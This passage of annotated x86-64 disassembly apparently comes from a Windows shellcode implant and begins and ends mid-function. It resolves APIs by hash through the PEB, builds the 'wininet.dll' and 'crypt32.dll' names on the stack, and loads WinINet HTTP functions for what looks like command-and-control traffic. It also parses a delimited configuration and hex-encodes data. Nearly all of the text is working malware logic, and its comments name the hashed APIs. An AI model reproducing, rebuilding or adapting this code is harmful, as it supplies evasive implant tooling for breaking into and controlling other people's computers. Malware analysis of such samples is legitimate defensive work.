.L217e:
    je .L24a0
.L2184:
    mov r8, rdx
.L2187:
    mov rdx, r9
.L218a:
    call .L4a0
.L218f:
    mov rbx, rax
.L2192:
    test rax, rax
.L2195:
    je .L223c
.L219b:
    mov rcx, rax
.L219e:
    call .L3680
.L21a3:
    mov edx, 8
.L21a8:
    mov rdi, rax
.L21ab:
    mov rax, qword ptr gs:[0x30]
.L21b4:
    mov rax, qword ptr [rax + 0x60]
.L21b8:
    lea r8d, [rdi + 1]
.L21bc:
    movsxd r8, r8d
.L21bf:
    mov rcx, qword ptr [rax + 0x30]
.L21c3:
    call qword ptr [r14 + 0x110]
.L21ca:
    movsxd r8, edi
.L21cd:
    mov rdx, rbx
.L21d0:
    mov rcx, rax
.L21d3:
    mov rsi, rax
.L21d6:
    call .L35a0
.L21db:
    mov r8, qword ptr [rsp + 0x88]
.L21e3:
    xor edx, edx
.L21e5:
    mov rax, qword ptr gs:[0x30]
.L21ee:
    mov rax, qword ptr [rax + 0x60]
.L21f2:
    mov rcx, qword ptr [rax + 0x30]
.L21f6:
    call qword ptr [r14 + 0x120]
.L21fd:
    mov rdx, rsi
.L2200:
    mov rcx, r14
.L2203:
    lea r8, [rsp + 0x88]
.L220b:
    mov qword ptr [rsp + 0x88], 0
.L2217:
    call .L3200
.L221c:
    mov r8, rsi
.L221f:
    xor edx, edx
.L2221:
    mov r13d, eax
.L2224:
    mov rax, qword ptr gs:[0x30]
.L222d:
    mov rax, qword ptr [rax + 0x60]
.L2231:
    mov rcx, qword ptr [rax + 0x30]
.L2235:
    call qword ptr [r14 + 0x120]
.L223c:
    mov rcx, qword ptr [rsp + 0x88]
.L2244:
    mov dword ptr [rsp + 0x20], 8
.L224c:
    mov r9, qword ptr [r14 + 0xc0]
.L2253:
    mov r8d, r13d
.L2256:
    mov rdx, rcx
.L2259:
    call .L1b0
.L225e:
    mov rax, qword ptr [rsp + 0x88]
.L2266:
    mov qword ptr [r14 + 0xc8], rax
.L226d:
    mov eax, r13d
.L2270:
    mov qword ptr [r14 + 0xd0], rax
.L2277:
    mov rcx, r12
.L227a:
    call qword ptr [r14 + 0x210]
.L2281:
    mov rcx, qword ptr [rsp + 0x48]
.L2286:
    call qword ptr [r14 + 0x210]
.L228d:
    mov rcx, qword ptr [rsp + 0x68]
.L2292:
    call qword ptr [r14 + 0x210]
.L2299:
    mov rax, qword ptr gs:[0x30]
.L22a2:
    mov rax, qword ptr [rax + 0x60]
.L22a6:
    mov r8, qword ptr [rsp + 0x90]
.L22ae:
    xor edx, edx
.L22b0:
    mov rcx, qword ptr [rax + 0x30]
.L22b4:
    call qword ptr [r14 + 0x120]
.L22bb:
    mov r8, qword ptr [rsp + 0x50]
.L22c0:
    xor edx, edx
.L22c2:
    mov rax, qword ptr gs:[0x30]
.L22cb:
    mov rax, qword ptr [rax + 0x60]
.L22cf:
    mov rcx, qword ptr [rax + 0x30]
.L22d3:
    call qword ptr [r14 + 0x120]
.L22da:
    mov r8, r15
.L22dd:
    xor edx, edx
.L22df:
    mov rax, qword ptr gs:[0x30]
.L22e8:
    mov rax, qword ptr [rax + 0x60]
.L22ec:
    mov rcx, qword ptr [rax + 0x30]
.L22f0:
    call qword ptr [r14 + 0x120]
.L22f7:
    mov r8, qword ptr [rsp + 0x58]
.L22fc:
    xor edx, edx
.L22fe:
    mov rax, qword ptr gs:[0x30]
.L2307:
    mov rax, qword ptr [rax + 0x60]
.L230b:
    mov rcx, qword ptr [rax + 0x30]
.L230f:
    call qword ptr [r14 + 0x120]
.L2316:
    lea rsp, [rbp - 0x38]
.L231a:
    pop rbx
.L231b:
    pop rsi
.L231c:
    pop rdi
.L231d:
    pop r12
.L231f:
    pop r13
.L2321:
    pop r14
.L2323:
    pop r15
.L2325:
    pop rbp
.L2326:
    ret
.L2327:
    .byte 0x66,0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop word ptr [rax + rax] */
.L2330:
    mov rdx, qword ptr [rsp + 0x58]
.L2335:
    mov rcx, r14
.L2338:
    mov r8d, ebx
.L233b:
    lea r9, [rsp + 0x90]
.L2343:
    lea rsi, [rsp + 0xb0]
.L234b:
    call .L34c0
.L2350:
    mov rcx, qword ptr [rsp + 0x90]
.L2358:
    jmp .L19fc
.L235d:
    .byte 0x0f,0x1f,0x00   /* nop dword ptr [rax] */
.L2360:
    mov r9d, 4
.L2366:
    mov r8, rbx
.L2369:
    mov edx, 0x1f
.L236e:
    mov rcx, r12
.L2371:
    call qword ptr [r14 + 0x1e8]
.L2378:
    jmp .L1e3b
.L237d:
    .byte 0x0f,0x1f,0x00   /* nop dword ptr [rax] */
.L2380:
    mov rax, qword ptr gs:[0x30]
.L2389:
    mov rax, qword ptr [rax + 0x60]
.L238d:
    lea r8d, [rsi + rsi]
.L2391:
    mov edx, 8
.L2396:
    lea rsi, [rsp + 0xb0]
.L239e:
    mov rcx, qword ptr [rax + 0x30]
.L23a2:
    call qword ptr [r14 + 0x110]
.L23a9:
    mov byte ptr [rsp + 0xb4], 0
.L23b1:
    mov qword ptr [rsp + 0x90], rax
.L23b9:
    mov rcx, rax
.L23bc:
    mov dword ptr [rsp + 0xb0], 0x78323025   /* literal "%02x" */
.L23c7:
    test ebx, ebx
.L23c9:
    je .L19fc
.L23cf:
    lea edi, [rbx - 1]
.L23d2:
    mov r12, qword ptr [rsp + 0x58]
.L23d7:
    xor ebx, ebx
.L23d9:
    lea rsi, [rsp + 0xb0]
.L23e1:
    jmp short .L23eb
.L23e3:
    .byte 0x0f,0x1f,0x44,0x00,0x00   /* nop dword ptr [rax + rax] */
.L23e8:
    mov rbx, rax
.L23eb:
    lea rcx, [rcx + rbx*2]
.L23ef:
    movzx r8d, byte ptr [r12 + rbx]
.L23f4:
    mov rdx, rsi
.L23f7:
    call qword ptr [r14 + 0x100]
.L23fe:
    mov rcx, qword ptr [rsp + 0x90]
.L2406:
    lea rax, [rbx + 1]
.L240a:
    cmp rdi, rbx
.L240d:
    jne short .L23e8
.L240f:
    jmp .L19fc
.L2414:
    .byte 0x0f,0x1f,0x40,0x00   /* nop dword ptr [rax] */
.L2418:
    mov rdx, qword ptr [rsp + 0x58]
.L241d:
    mov rcx, r14
.L2420:
    mov r8d, ebx
.L2423:
    lea r9, [rsp + 0x90]
.L242b:
    lea rsi, [rsp + 0xb0]
.L2433:
    call .L3300
.L2438:
    mov rcx, qword ptr [rsp + 0x90]
.L2440:
    jmp .L19fc
.L2445:
    .byte 0x0f,0x1f,0x00   /* nop dword ptr [rax] */
.L2448:
    mov r13, qword ptr [rsp + 0x50]
.L244d:
    mov rbx, qword ptr [r14 + 0x1f8]
.L2454:
    mov rcx, r13
.L2457:
    call .L3680
.L245c:
    mov r9, r13
.L245f:
    xor r8d, r8d
.L2462:
    xor edx, edx
.L2464:
    mov dword ptr [rsp + 0x20], eax
.L2468:
    mov rcx, r12
.L246b:
    call rbx
.L246d:
    jmp .L1f50
.L2472:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L2478:
    mov rax, qword ptr gs:[0x30]
.L2481:
    mov rax, qword ptr [rax + 0x60]
.L2485:
    mov r15, qword ptr [rsp + 0x40]
.L248a:
    mov r8, rbx
.L248d:
    xor edx, edx
.L248f:
    mov rcx, qword ptr [rax + 0x30]
.L2493:
    call qword ptr [r14 + 0x120]
.L249a:
    jmp .L2165
.L249f:
    nop
.L24a0:
    test r9, r9
.L24a3:
    jne .L2184
.L24a9:
    lea r8, [rsp + 0x98]
.L24b1:
    mov rcx, r14
.L24b4:
    mov qword ptr [rsp + 0x98], 0
.L24c0:
    call .L3200
.L24c5:
    mov r8, qword ptr [rsp + 0x88]
.L24cd:
    xor edx, edx
.L24cf:
    mov r13d, eax
.L24d2:
    mov rax, qword ptr gs:[0x30]
.L24db:
    mov rax, qword ptr [rax + 0x60]
.L24df:
    mov rcx, qword ptr [rax + 0x30]
.L24e3:
    call qword ptr [r14 + 0x120]
.L24ea:
    mov rcx, qword ptr [rsp + 0x98]
.L24f2:
    mov qword ptr [rsp + 0x88], rcx
.L24fa:
    jmp .L2244
.L24ff:
    nop
.L2500:
    mov rcx, qword ptr [r14 + 0x70]
.L2504:
    mov rbx, qword ptr [r14 + 0x1e8]
.L250b:
    call .L3680
.L2510:
    mov r8, qword ptr [r14 + 0x70]
.L2514:
    mov edx, 0x2c
.L2519:
    mov rcx, r12
.L251c:
    lea r9d, [rax + 1]
.L2520:
    call rbx
.L2522:
    jmp .L1dd7
.L2527:
    .byte 0x66,0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop word ptr [rax + rax] */
.L2530:
    mov rcx, qword ptr [r14 + 0x68]
.L2534:
    mov rbx, qword ptr [r14 + 0x1e8]
.L253b:
    call .L3680
.L2540:
    mov r8, qword ptr [r14 + 0x68]
.L2544:
    mov edx, 0x2b
.L2549:
    mov rcx, r12
.L254c:
    lea r9d, [rax + 1]
.L2550:
    call rbx
.L2552:
    jmp .L1d71
.L2557:
    nop
.L2558:
    nop
.L2559:
    nop
.L255a:
    nop
.L255b:
    nop
.L255c:
    nop
.L255d:
    nop
.L255e:
    nop
.L255f:
    nop
.L2560:
    push rbp
.L2561:
    mov rbp, rsp
.L2564:
    push r15
.L2566:
    mov r15d, 0x656e
.L256c:
    push r14
.L256e:
    mov r14, rcx
.L2571:
    push r13
.L2573:
    mov r13d, 0x6c6c
.L2579:
    push r12
.L257b:
    mov r12, rdx
.L257e:
    mov edx, 0x6977
.L2583:
    push rdi
.L2584:
    mov edi, 0x6c6c
.L2589:
    push rsi
.L258a:
    mov esi, 0x7079
.L258f:
    push rbx
.L2590:
    mov ebx, r8d
.L2593:
    mov r8d, 0x7263
.L2599:
    and rsp, 0xfffffffffffffff0
.L259d:
    sub rsp, 0x110
.L25a4:
    mov word ptr [rsp + 0xa4], r8w
.L25ad:
    mov r8, qword ptr [rcx + 0xd8]
.L25b4:
    mov word ptr [rsp + 0x98], dx
.L25bc:
    mov edx, 0x45fdbaf4   /* API hash 0x45fdbaf4 -> RtlExitUserThread */
.L25c1:
    call .L610
.L25c6:
    mov r8, qword ptr [r14 + 0xd8]
.L25cd:
    mov edx, 0xdf411511   /* API hash 0xdf411511 -> NtAllocateVirtualMemory */
.L25d2:
    mov r9d, 0x2e74
.L25d8:
    mov r10d, 0x2e32
.L25de:
    mov r11d, 0x696e
.L25e4:
    mov rcx, r14
.L25e7:
    mov word ptr [rsp + 0x9e], r9w
.L25f0:
    mov word ptr [rsp + 0xaa], r10w
.L25f9:
    mov word ptr [rsp + 0x9a], r11w
.L2602:
    mov word ptr [rsp + 0xa6], si
.L260a:
    mov qword ptr [r14 + 0x108], rax
.L2611:
    mov byte ptr [rsp + 0xa0], 0x64
.L2619:
    mov byte ptr [rsp + 0xac], 0x64
.L2621:
    call .L610
.L2626:
    mov r8d, 1
.L262c:
    xor edx, edx
.L262e:
    mov rcx, rax
.L2631:
    mov qword ptr [r14 + 0x128], rax
.L2638:
    call .Ldd0
.L263d:
    mov rcx, qword ptr [r14 + 0x128]
.L2644:
    mov word ptr [r14 + 0x178], ax
.L264c:
    call .Laf0
.L2651:
    mov r8, qword ptr [r14 + 0xd8]
.L2658:
    mov rcx, r14
.L265b:
    mov edx, 0xd811ed97   /* API hash 0xd811ed97 -> RtlAllocateHeap */
.L2660:
    mov word ptr [rsp + 0xa1], di
.L2668:
    lea rdi, [rsp + 0x7c]
.L266d:
    mov word ptr [rsp + 0xad], r13w
.L2676:
    lea r13, [rsp + 0xb0]
.L267e:
    mov qword ptr [r14 + 0x188], rax
.L2685:
    mov byte ptr [rsp + 0xa3], 0
.L268d:
    mov byte ptr [rsp + 0xaf], 0
.L2695:
    call .L610
.L269a:
    mov r8, qword ptr [r14 + 0xd8]
.L26a1:
    mov edx, 0xcf5cd418   /* API hash 0xcf5cd418 -> RtlReAllocateHeap */
.L26a6:
    mov rcx, r14
.L26a9:
    mov qword ptr [r14 + 0x110], rax
.L26b0:
    call .L610
.L26b5:
    mov r8, qword ptr [r14 + 0xe0]
.L26bc:
    mov edx, 0x96846bc1   /* API hash 0x96846bc1 -> LoadLibraryA */
.L26c1:
    mov rcx, r14
.L26c4:
    mov qword ptr [r14 + 0x118], rax
.L26cb:
    call .L610
.L26d0:
    mov edx, 0x3374
.L26d5:
    mov r8, rdi
.L26d8:
    mov rcx, r14
.L26db:
    mov word ptr [rsp + 0x9c], r15w
.L26e4:
    lea r15, [rsp + 0x98]
.L26ec:
    mov word ptr [rsp + 0xa8], dx
.L26f4:
    mov rdx, r13
.L26f7:
    mov qword ptr [r14 + 0xf8], rax
.L26fe:
    mov dword ptr [rsp + 0x7c], 0
.L2706:
    mov qword ptr [rsp + 0xb0], rax
.L270e:
    mov qword ptr [rsp + 0xb8], 1
.L271a:
    mov qword ptr [rsp + 0xc0], r15
.L2722:
    call .L13c0
.L2727:
    mov r8, rdi
.L272a:
    mov rcx, r14
.L272d:
    mov rdx, r13
.L2730:
    mov qword ptr [rsp + 0xb8], 1
.L273c:
    mov rsi, rax
.L273f:
    mov rax, qword ptr [r14 + 0xf8]
.L2746:
    mov qword ptr [rsp + 0xb0], rax
.L274e:
    lea rax, [rsp + 0xa4]
.L2756:
    mov qword ptr [rsp + 0x68], rax
.L275b:
    mov qword ptr [rsp + 0xc0], rax
.L2763:
    call .L13c0
.L2768:
    mov ecx, dword ptr [rsp + 0x7c]
.L276c:
    mov rdi, rax
.L276f:
    test ecx, ecx
.L2771:
    jne short .L278f
.L2773:
    mov rcx, r15
.L2776:
    call qword ptr [r14 + 0xf8]
.L277d:
    mov rcx, qword ptr [rsp + 0x68]
.L2782:
    mov rsi, rax
.L2785:
    call qword ptr [r14 + 0xf8]
.L278c:
    mov rdi, rax
.L278f:
    mov r8, rsi
.L2792:
    mov edx, 0x3a8271c1   /* API hash 0x3a8271c1 -> InternetOpenA */
.L2797:
    mov rcx, r14
.L279a:
    call .L610
.L279f:
    mov r8, rsi
.L27a2:
    mov edx, 0x4d4b1176   /* API hash 0x4d4b1176 -> InternetConnectA */
.L27a7:
    mov rcx, r14
.L27aa:
    mov qword ptr [r14 + 0x1d0], rax
.L27b1:
    call .L610
.L27b6:
    mov r8, rsi
.L27b9:
    mov edx, 0x815d4594   /* API hash 0x815d4594 -> HttpOpenRequestA */
.L27be:
    mov rcx, r14
.L27c1:
    mov qword ptr [r14 + 0x1d8], rax
.L27c8:
    call .L610
.L27cd:
    mov r8, rsi
.L27d0:
    mov edx, 0x4e850e9d   /* API hash 0x4e850e9d -> InternetSetOptionA */
.L27d5:
    mov rcx, r14
.L27d8:
    mov qword ptr [r14 + 0x1e0], rax
.L27df:
    call .L610
.L27e4:
    mov r8, rsi
.L27e7:
    mov edx, 0xf4bfe200   /* API hash 0xf4bfe200 -> HttpAddRequestHeadersA */
.L27ec:
    mov rcx, r14
.L27ef:
    mov qword ptr [r14 + 0x1e8], rax
.L27f6:
    call .L610
.L27fb:
    mov r8, rsi
.L27fe:
    mov edx, 0xec855045   /* API hash 0xec855045 -> HttpSendRequestA */
.L2803:
    mov rcx, r14
.L2806:
    mov qword ptr [r14 + 0x1f0], rax
.L280d:
    call .L610
.L2812:
    mov r8, rsi
.L2815:
    mov edx, 0xf756e153   /* API hash 0xf756e153 -> InternetQueryDataAvailable */
.L281a:
    mov rcx, r14
.L281d:
    mov qword ptr [r14 + 0x1f8], rax
.L2824:
    call .L610
.L2829:
    mov r8, rsi
.L282c:
    mov edx, 0xb95b24   /* API hash 0x00b95b24 -> InternetReadFile */
.L2831:
    mov rcx, r14
.L2834:
    mov qword ptr [r14 + 0x200], rax
.L283b:
    call .L610
.L2840:
    mov r8, rsi
.L2843:
    mov edx, 0xce9b0ac8   /* API hash 0xce9b0ac8 -> InternetCloseHandle */
.L2848:
    mov rcx, r14
.L284b:
    mov qword ptr [r14 + 0x208], rax
.L2852:
    call .L610
.L2857:
    mov r8, rdi
.L285a:
    mov edx, 0x62cfe28a   /* API hash 0x62cfe28a -> CryptStringToBinaryA */
.L285f:
    mov rcx, r14
.L2862:
    mov qword ptr [r14 + 0x210], rax
.L2869:
    call .L610
.L286e:
    mov r8, rdi
.L2871:
    mov edx, 0xfd2d2a7   /* API hash 0x0fd2d2a7 -> CryptBinaryToStringA */
.L2876:
    mov rcx, r14
.L2879:
    mov qword ptr [r14 + 0x218], rax
.L2880:
    lea rdi, [rsp + 0x80]
.L2888:
    call .L610
.L288d:
    lea r8d, [rbx + 1]
.L2891:
    mov edx, 8
.L2896:
    mov qword ptr [r14 + 0x220], rax
.L289d:
    mov rax, qword ptr gs:[0x30]
.L28a6:
    mov rax, qword ptr [rax + 0x60]
.L28aa:
    mov rcx, qword ptr [rax + 0x30]
.L28ae:
    call qword ptr [r14 + 0x110]
.L28b5:
    mov rcx, r12
.L28b8:
    lea r8d, [rbx - 8]
.L28bc:
    mov dword ptr [rsp + 0x20], 8
.L28c4:
    mov rsi, rax
.L28c7:
    mov eax, ebx
.L28c9:
    lea rax, [r12 + rax - 8]
.L28ce:
    mov rdx, rsi
.L28d1:
    mov r9, rax
.L28d4:
    mov qword ptr [rsp + 0x68], rax
.L28d9:
    call .L1b0
.L28de:
    mov r9d, ebx
.L28e1:
    mov r8, rsi
.L28e4:
    mov rdx, rdi
.L28e7:
    mov dword ptr [rsp + 0x20], 0x7c
.L28ef:
    mov rcx, r14
.L28f2:
    mov dword ptr [rsp + 0x80], 0
.L28fd:
    call .L3a0
.L2902:
    mov r9d, ebx
.L2905:
    mov r8, rsi
.L2908:
    mov rdx, rdi
.L290b:
    mov dword ptr [rsp + 0x20], 0x7c
.L2913:
    mov rcx, r14
.L2916:
    mov qword ptr [r14 + 0x60], rax
.L291a:
    call .L3a0
.L291f:
    mov r9d, ebx
.L2922:
    mov r8, rsi
.L2925:
    mov rdx, rdi
.L2928:
    mov dword ptr [rsp + 0x20], 0x7c
.L2930:
    mov rcx, r14
.L2933:
    mov qword ptr [r14 + 0x68], rax
.L2937:
    call .L3a0
.L293c:
    mov r12, rax
.L293f:
    test rax, rax
.L2942:
    je short .L2970
.L2944:
    lea r8, [r14 + 0x70]
.L2948:
    mov rdx, rax
.L294b:
    mov rcx, r14
.L294e:
    call .L3200
.L2953:
    mov r8, r12
.L2956:
    xor edx, edx
.L2958:
    mov rax, qword ptr gs:[0x30]
.L2961:
    mov rax, qword ptr [rax + 0x60]
.L2965:
    mov rcx, qword ptr [rax + 0x30]
.L2969:
    call qword ptr [r14 + 0x120]
.L2970:
    mov r9d, ebx
.L2973:
    mov r8, rsi
.L2976:
    mov rdx, rdi
.L2979:
    mov rcx, r14
.L297c:
    mov dword ptr [rsp + 0x20], 0x7c
.L2984:
    call .L3a0
.L2989:
    mov r15, rax
.L298c:
    test rax, rax
.L298f:
    je short .L29a0
.L2991:
    lea r8, [r14 + 0x78]
.L2995:
    mov rdx, rax
.L2998:
    mov rcx, r14
.L299b:
    call .L3200
.L29a0:
    mov r9d, ebx
.L29a3:
    mov r8, rsi
.L29a6:
    mov rdx, rdi
.L29a9:
    mov rcx, r14
.L29ac:
    mov dword ptr [rsp + 0x20], 0x7c
.L29b4:
    call .L3a0
.L29b9:
    mov qword ptr [rsp + 0x60], rax
.L29be:
    test rax, rax
.L29c1:
    je short .L29d5
.L29c3:
    lea r8, [r14 + 0x80]
.L29ca:
    mov rdx, rax
.L29cd:
    mov rcx, r14
.L29d0:
    call .L3200
.L29d5:
    mov r9d, ebx
.L29d8:
    mov r8, rsi
.L29db:
    mov rdx, rdi
.L29de:
    mov rcx, r14
.L29e1:
    mov dword ptr [rsp + 0x20], 0x7c
.L29e9:
    call .L3a0
.L29ee:
    mov r13, rax
.L29f1:
    test rax, rax
.L29f4:
    je short .L2a08
.L29f6:
    lea r8, [r14 + 0x88]
.L29fd:
    mov rdx, rax
.L2a00:
    mov rcx, r14
.L2a03:
    call .L3200
.L2a08:
    mov r9d, ebx
.L2a0b:
    mov r8, rsi
.L2a0e:
    mov rdx, rdi
.L2a11:
    mov rcx, r14
.L2a14:
    mov dword ptr [rsp + 0x20], 0x7c
.L2a1c:
    call .L3a0
.L2a21:
    mov qword ptr [rsp + 0x58], rax
.L2a26:
    test rax, rax
.L2a29:
    je short .L2a3d
.L2a2b:
    lea r8, [r14 + 0x90]
.L2a32:
    mov rdx, rax
.L2a35:
    mov rcx, r14
.L2a38:
    call .L3200
.L2a3d:
    mov r9d, ebx
.L2a40:
    mov r8, rsi
.L2a43:
    mov rdx, rdi
.L2a46:
    mov rcx, r14
.L2a49:
    mov dword ptr [rsp + 0x20], 0x7c
.L2a51:
    call .L3a0
.L2a56:
    mov rcx, rax
.L2a59:
    call .L31c0
.L2a5e:
    mov r9d, ebx
.L2a61:
    mov r8, rsi
.L2a64:
    mov rdx, rdi
.L2a67:
    mov dword ptr [rsp + 0x20], 0x7c
.L2a6f:
    mov rcx, r14
.L2a72:
    mov dword ptr [r14 + 0xac], eax
.L2a79:
    call .L3a0
.L2a7e:
    mov rcx, rax
.L2a81:
    mov qword ptr [rsp + 0x50], rax
.L2a86:
    call .L31c0
.L2a8b:
    mov r9d, ebx
.L2a8e:
    mov r8, rsi
.L2a91:
    mov rdx, rdi
.L2a94:
    mov dword ptr [rsp + 0x20], 0x7c
.L2a9c:
    mov rcx, r14
.L2a9f:
    mov dword ptr [r14 + 0xa8], eax
.L2aa6:
    call .L3a0
.L2aab:
    mov r9d, ebx
.L2aae:
    mov r8, rsi
.L2ab1:
    mov rdx, rdi
.L2ab4:
    mov dword ptr [rsp + 0x20], 0x7c
.L2abc:
    mov rcx, r14
.L2abf:
    mov qword ptr [r14], rax
.L2ac2:
    call .L3a0
.L2ac7:
    mov rcx, rax
.L2aca:
    mov qword ptr [rsp + 0x48], rax
.L2acf:
    call .L31c0
.L2ad4:
    mov r9d, ebx
.L2ad7:
    mov r8, rsi
.L2ada:
    mov rdx, rdi
.L2add:
    mov dword ptr [rsp + 0x20], 0x7c
.L2ae5:
    mov rcx, r14
.L2ae8:
    mov dword ptr [r14 + 0xa4], eax
.L2aef:
    call .L3a0
.L2af4:
    mov r9d, ebx
.L2af7:
    mov r8, rsi
.L2afa:
    mov rdx, rdi
.L2afd:
    mov dword ptr [rsp + 0x20], 0x7c
.L2b05:
    mov rcx, r14
.L2b08:
    mov qword ptr [r14 + 0xb8], rax
.L2b0f:
    call .L3a0
.L2b14:
    mov r9d, ebx
.L2b17:
    mov r8, rsi
.L2b1a:
    mov rdx, rdi
.L2b1d:
    mov dword ptr [rsp + 0x20], 0x7c
.L2b25:
    mov rcx, r14
.L2b28:
    mov qword ptr [r14 + 0xb0], rax
.L2b2f:
    call .L3a0
.L2b34:
    mov r9d, ebx
.L2b37:
    mov r8, rsi
.L2b3a:
    mov rdx, rdi
.L2b3d:
    mov dword ptr [rsp + 0x20], 0x7c
.L2b45:
    mov rcx, r14
.L2b48:
    mov qword ptr [r14 + 0x98], rax
.L2b4f:
    call .L3a0
.L2b54:
    mov qword ptr [r14 + 8], rax
.L2b58:
    jmp short .L2bb2
.L2b5a:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L2b60:
    movsxd rax, dword ptr [r14 + 0xa0]
.L2b67:
    mov rdx, r12
.L2b6a:
    mov rcx, r14
.L2b6d:
    lea r8, [r14 + rax*8 + 0x10]
.L2b72:
    call .L3200
.L2b77:
    xor edx, edx
.L2b79:
    mov r8, r12
.L2b7c:
    mov rax, qword ptr gs:[0x30]
.L2b85:
    mov rax, qword ptr [rax + 0x60]
.L2b89:
    mov rcx, qword ptr [rax + 0x30]
.L2b8d:
    call qword ptr [r14 + 0x120]
.L2b94:
    movsxd rdx, dword ptr [r14 + 0xa0]
.L2b9b:
    mov rax, rdx
.L2b9e:
    mov rdx, qword ptr [r14 + rdx*8 + 0x10]
.L2ba3:
    cmp byte ptr [rdx], 0x7c
.L2ba6:
    je short .L2bf0
.L2ba8:
    add eax, 1
.L2bab:
    mov dword ptr [r14 + 0xa0], eax
.L2bb2:
    mov r9d, ebx
.L2bb5:
    mov r8, rsi
.L2bb8:
    mov rdx, rdi
.L2bbb:
    mov rcx, r14
.L2bbe:
    mov dword ptr [rsp + 0x20], 0x2c
.L2bc6:
    call .L3a0
.L2bcb:
    mov r12, rax
.L2bce:
    test rax, rax
.L2bd1:
    jne short .L2b60
.L2bd3:
    mov eax, dword ptr [r14 + 0xa0]
.L2bda:
    sub eax, 1
.L2bdd:
    cdqe
.L2bdf:
    mov rbx, qword ptr [r14 + rax*8 + 0x10]
.L2be4:
    mov rcx, rbx
.L2be7:
    call .L3680
.L2bec:
    mov byte ptr [rbx + rax], 0
.L2bf0:
    mov rax, qword ptr [rsp + 0x68]
.L2bf5:
    mov rcx, r14
.L2bf8:
    mov qword ptr [r14 + 0xc0], rax
.L2bff:
    call .L1880
.L2c04:
    xor edx, edx
.L2c06:
    mov r8, qword ptr [r14 + 0x60]
.L2c0a:
    mov rax, qword ptr gs:[0x30]
.L2c13:
    mov rax, qword ptr [rax + 0x60]
.L2c17:
    mov rcx, qword ptr [rax + 0x30]
.L2c1b:
    call qword ptr [r14 + 0x120]
.L2c22:
    xor edx, edx
.L2c24:
    mov r8, qword ptr [r14 + 0x68]
.L2c28:
    mov rax, qword ptr gs:[0x30]
.L2c31:
    mov rax, qword ptr [rax + 0x60]
.L2c35:
    mov rcx, qword ptr [rax + 0x30]
.L2c39:
    call qword ptr [r14 + 0x120]
.L2c40:
    xor edx, edx
.L2c42:
    mov r8, qword ptr [r14 + 0x70]
.L2c46:
    mov rax, qword ptr gs:[0x30]
.L2c4f:
    mov rax, qword ptr [rax + 0x60]
.L2c53:
    mov rcx, qword ptr [rax + 0x30]
.L2c57:
    call qword ptr [r14 + 0x120]
.L2c5e:
    xor edx, edx
.L2c60:
    mov r8, qword ptr [r14 + 0x78]
.L2c64:
    mov rax, qword ptr gs:[0x30]
.L2c6d:
    mov rax, qword ptr [rax + 0x60]
.L2c71:
    mov rcx, qword ptr [rax + 0x30]
.L2c75:
    call qword ptr [r14 + 0x120]
.L2c7c:
    xor edx, edx
.L2c7e:
    mov r8, qword ptr [r14 + 0x80]
.L2c85:
    mov rax, qword ptr gs:[0x30]
.L2c8e:
    mov rax, qword ptr [rax + 0x60]
.L2c92:
    mov rcx, qword ptr [rax + 0x30]
.L2c96:
    call qword ptr [r14 + 0x120]
.L2c9d:
    xor edx, edx
.L2c9f:
    mov r8, qword ptr [r14 + 0x88]
.L2ca6:
    mov rax, qword ptr gs:[0x30]
.L2caf:
    mov rax, qword ptr [rax + 0x60]
.L2cb3:
    mov rcx, qword ptr [rax + 0x30]
.L2cb7:
    call qword ptr [r14 + 0x120]
.L2cbe:
    xor edx, edx
.L2cc0:
    mov r8, qword ptr [r14 + 0x90]
.L2cc7:
    mov rax, qword ptr gs:[0x30]
.L2cd0:
    mov rax, qword ptr [rax + 0x60]
.L2cd4:
    mov rcx, qword ptr [rax + 0x30]
.L2cd8:
    call qword ptr [r14 + 0x120]
.L2cdf:
    xor edx, edx
.L2ce1:
    mov r8, qword ptr [rsp + 0x50]
.L2ce6:
    mov rax, qword ptr gs:[0x30]
.L2cef:
    mov rax, qword ptr [rax + 0x60]
.L2cf3:
    mov rcx, qword ptr [rax + 0x30]
.L2cf7:
    call qword ptr [r14 + 0x120]
.L2cfe:
    xor edx, edx
.L2d00:
    mov r8, qword ptr [r14]
.L2d03:
    mov rax, qword ptr gs:[0x30]
.L2d0c:
    mov rax, qword ptr [rax + 0x60]
.L2d10:
    mov rcx, qword ptr [rax + 0x30]
.L2d14:
    call qword ptr [r14 + 0x120]
.L2d1b:
    mov r8, qword ptr [rsp + 0x48]
.L2d20:
    xor edx, edx
.L2d22:
    mov rax, qword ptr gs:[0x30]
.L2d2b:
    mov rax, qword ptr [rax + 0x60]
.L2d2f:
    mov rcx, qword ptr [rax + 0x30]
.L2d33:
    call qword ptr [r14 + 0x120]
.L2d3a:
    mov r8, qword ptr [r14 + 0xb8]
.L2d41:
    mov rax, qword ptr gs:[0x30]
.L2d4a:
    mov rax, qword ptr [rax + 0x60]
.L2d4e:
    xor edx, edx
.L2d50:
    mov rcx, qword ptr [rax + 0x30]
.L2d54:
    call qword ptr [r14 + 0x120]
.L2d5b:
    mov r8, qword ptr [r14 + 0xb0]
.L2d62:
    xor edx, edx
.L2d64:
    mov rax, qword ptr gs:[0x30]
.L2d6d:
    mov rax, qword ptr [rax + 0x60]
.L2d71:
    mov rcx, qword ptr [rax + 0x30]
.L2d75:
    call qword ptr [r14 + 0x120]
.L2d7c:
    mov r8, qword ptr [r14 + 0x98]
.L2d83:
    xor edx, edx
.L2d85:
    mov rax, qword ptr gs:[0x30]
.L2d8e:
    mov rax, qword ptr [rax + 0x60]
.L2d92:
    mov rcx, qword ptr [rax + 0x30]
.L2d96:
    call qword ptr [r14 + 0x120]
.L2d9d:
    mov r8, qword ptr [r14 + 8]
.L2da1:
    xor edx, edx
.L2da3:
    mov rax, qword ptr gs:[0x30]
.L2dac:
    mov rax, qword ptr [rax + 0x60]
.L2db0:
    mov rcx, qword ptr [rax + 0x30]
.L2db4:
    call qword ptr [r14 + 0x120]
.L2dbb:
    mov r8, rsi
.L2dbe:
    xor edx, edx
.L2dc0:
    mov rax, qword ptr gs:[0x30]
.L2dc9:
    mov rax, qword ptr [rax + 0x60]
.L2dcd:
    mov rcx, qword ptr [rax + 0x30]
.L2dd1:
    call qword ptr [r14 + 0x120]
.L2dd8:
    mov r8, r15
.L2ddb:
    xor edx, edx
.L2ddd:
    mov rax, qword ptr gs:[0x30]
.L2de6:
    mov rax, qword ptr [rax + 0x60]
.L2dea:
    mov rcx, qword ptr [rax + 0x30]
